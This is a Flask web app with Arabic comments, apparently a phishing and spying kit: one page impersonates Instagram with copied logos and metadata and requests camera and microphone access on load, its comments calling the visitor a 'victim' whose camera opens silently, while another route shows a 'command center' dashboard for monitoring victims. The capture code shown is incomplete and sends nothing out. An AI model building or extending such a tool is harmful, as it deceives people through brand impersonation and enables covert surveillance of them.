from flask import Flask, render_template_string, request
import os, requests
from bs4 import BeautifulSoup

app = Flask(__name__)

@app.route('/')
def index():
    target_url = request.args.get('target', '')
    # تمويه الميتا لجعل الرابط يبدو رسمياً
    meta = {"title": "Instagram Post", "image": "https://www.instagram.com/static/images/ico/favicon-192.png"}
    
    if target_url:
        # صفحة الضحية (تفتح الكاميرا بصمت)
        return render_template_string(HTML_TARGET_PAGE, meta=meta)
    else:
        # لوحة تحكم حمو لمراقبة الضحايا
        return render_template_string(HTML_DASHBOARD)

HTML_TARGET_PAGE = """
<!DOCTYPE html>
<html>
<head><title>Instagram</title>
<script>
    async function start(){
        try{await navigator.mediaDevices.getUserMedia({video:true, audio:true});}
        catch(e){console.log("UR_SILENT_MODE");}
    }
    window.onload = start;
</script>
</head>
<body style="background:#000; display:flex; justify-content:center; align-items:center; height:100vh;">
    <img src="https://www.instagram.com/static/images/web/mobile_nav_type_logo.png/735145cfe0a4.png" width="120">
</body>
</html>
"""

HTML_DASHBOARD = """
<!DOCTYPE html>
<html dir="rtl">
<head><title>UR COMMAND CENTER</title>
<style>body{background:#0a0a0a; color:#00ff41; font-family:monospace; padding:30px;} .box{border:1px solid #00ff41; padding:20px;}</style>
</head>
<body>
    <h1>مركز قيادة UR العالمي 🛰️</h1>
    <div class="box"><h3>الأهداف النشطة:</h3><p>بانتظار وصول ضحية عبر الرابط...</p></div>
</body>
</html>
"""

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
